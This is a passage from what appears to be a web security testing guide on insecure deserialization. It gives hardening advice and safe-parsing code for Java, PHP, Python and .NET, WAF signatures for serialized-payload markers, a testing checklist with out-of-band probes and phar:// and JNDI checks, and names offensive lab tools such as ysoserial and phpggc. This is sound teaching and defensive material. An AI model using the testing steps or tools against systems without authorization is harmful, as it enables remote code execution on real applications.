   - Jackson: never call `enableDefaultTyping()`; use `@JsonTypeInfo` with a strict `PolymorphicTypeValidator` allowlist if truly needed.
   - Fastjson: keep autotype off; avoid `autoType` and untrusted `@type`.
   - Json.NET: `TypeNameHandling.None` (default); never `All`/`Auto` on untrusted input.
   - XStream: call `XStream.setupDefaultSecurity` and `allowTypes`/`allowTypesByWildcard` with a strict allowlist.
3. **Use allowlists for types** if object deserialization is unavoidable:
   - Java: `ObjectInputFilter` (`jdk.serialFilter`) with a strict allowlist, or a custom `ObjectInputStream.resolveClass` allowlist.
   - PHP: `unserialize($data, ['allowed_classes' => [Known::class]])` and `phar.readonly=1`; prefer JSON.
   - Python: `yaml.safe_load`, never `yaml.load` without `SafeLoader`; avoid pickle for untrusted input; if pickle is unavoidable, a strict `find_class` allowlist with no `builtins`.
4. **Authenticate and encrypt serialized state**: HMAC over cookies/ViewState/blobs with a strong, rotated key; in ASP.NET set a per-app `machineKey` (AES/SHA256, `IsolateApps`) and enforce MAC. Do not rely on obscurity.

### 11.2 Implementation sketch

```python
# Python: accept JSON only; reject pickle/YAML tags
import json
from flask import request, abort

ALLOWED = {"name", "email", "theme"}

def parse_profile():
    body = request.get_json(silent=True)
    if not isinstance(body, dict) or set(body) - ALLOWED:
        abort(400)
    return {k: str(body[k])[:200] for k in body}
```

```java
// Java: strict filter on any unavoidable ObjectInputStream
ObjectInputFilter filter = ObjectInputFilter.Config.createFilter(
    "com.example.dto.Profile;java.base/java.lang.String;java.base/java.lang.Number;!*");
ois.setObjectInputFilter(filter);
```

```php
// PHP: JSON + typed reconstruction; if unserialize is unavoidable
$data = json_decode($input, true, 16, JSON_THROW_ON_ERROR);
$profile = new Profile($data['name'] ?? '', $data['theme'] ?? 'light');
// $obj = unserialize($blob, ['allowed_classes' => [Profile::class]]);
```

### 11.3 Defense in depth

- **Network/JNDI**: block outbound LDAP/RMI/DNS from app servers where not needed; set `com.sun.jndi.ldap.object.trustURLCodebase=false` (default on modern JDKs) and restrict `trustSerialData`; avoid `InitialContext.lookup` on user input.
- **Patch**: keep Jackson, Fastjson, XStream, Spring, Commons-Collections, phpggc-targeted libraries, YAML parsers, and Node serializers current.
- **WAF/RASP**: signatures for `rO0AB`, `AC ED 00 05`, `O:`, `_$$ND_FUNC$$_`, `!!python/object` catch naive payloads only; do not treat as a boundary.
- **Logging/alerting**: alert on deserialization errors, unexpected class names, `phar://` paths, and outbound LDAP/RMI.
- **Secrets**: never store `secret_key_base`, `APP_KEY`, `machineKey`, or signing keys in client-accessible places; rotate if leaked.
- **Sandboxing**: run processors/import workers with no cloud role and restricted egress.

---

## 12. Checklist

- [ ] Mapped serialized data in cookies, hidden fields, API bodies, session stores, queues, uploads
- [ ] Decoded Base64/gzip and identified the format with the signature table
- [ ] Checked for `__VIEWSTATE`, `rO0AB`, `O:`, `C:`, `gASV`/`gAJ`, `BAh`, `H4sI`, `$type`/`@type`
- [ ] Confirmed deserialization with an OOB-only probe (URLDNS / DNS)
- [ ] Identified language, framework, version, and gadget-rich libraries
- [ ] Tested PHP `phar://` via file functions and upload (automatic metadata deserialization on PHP < 8.0; on PHP 8.0+ checked for explicit `getMetadata()` calls)
- [ ] Tested polymorphic JSON typing (Jackson/Fastjson/Json.NET/XStream)
- [ ] Tested auth/cookie tampering and integrity checks (MAC/signature)
- [ ] Tested JNDI/LDAP/RMI paths and JDK restrictions
- [ ] Checked ViewState MAC and `machineKey` exposure
- [ ] Tested restricted unpickler/filter edge cases in a lab
- [ ] Confirmed benign code execution only if authorized; cleaned up payloads/artifacts
- [ ] Reported the entry point, format, gadget chain, and root cause (no native deserialization)

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — insecure deserialization labs (PHP, Java, .NET, Node).
- **OWASP Juice Shop**, **bWAPP**, **WebGoat** deserialization lessons; **HackTheBox** and **TryHackMe** rooms.
- **ysoserial** (Java) and **ysoserial.net** wikis — payload generation, gadget families, ViewState usage.
- **phpggc** — PHP gadget chain generator and PHAR support.
- **marshalsec** — JNDI/LDAP/RMI reference servers and JSON/XML gadget research.
- **JNDI-Exploit-Kit**, **GadgetProbe** — lab tooling for classpath probing and JNDI.
- **OWASP**: Deserialization Cheat Sheet, WSTG-CLNT-11 / WSTG-INPV, ASVS V8/V12.
- Java JEP 290 (`ObjectInputFilter`) documentation; Django/PyYAML `safe_load`; Json.NET `TypeNameHandling` guidance; Fastjson safe-mode docs.
- **PortSwigger Research / Black Hat** talks on PHP PHAR deserialization, Java deserialization filters, and .NET ViewState.

**Next:** [13 Access control and IDOR](13-access-control-idor.md) · [Chains: upload → RCE](../chains/05-upload-to-rce.md) · [Payload card](../payloads/deserialization.md) · [LFI/traversal](08-lfi-rfi-traversal.md)
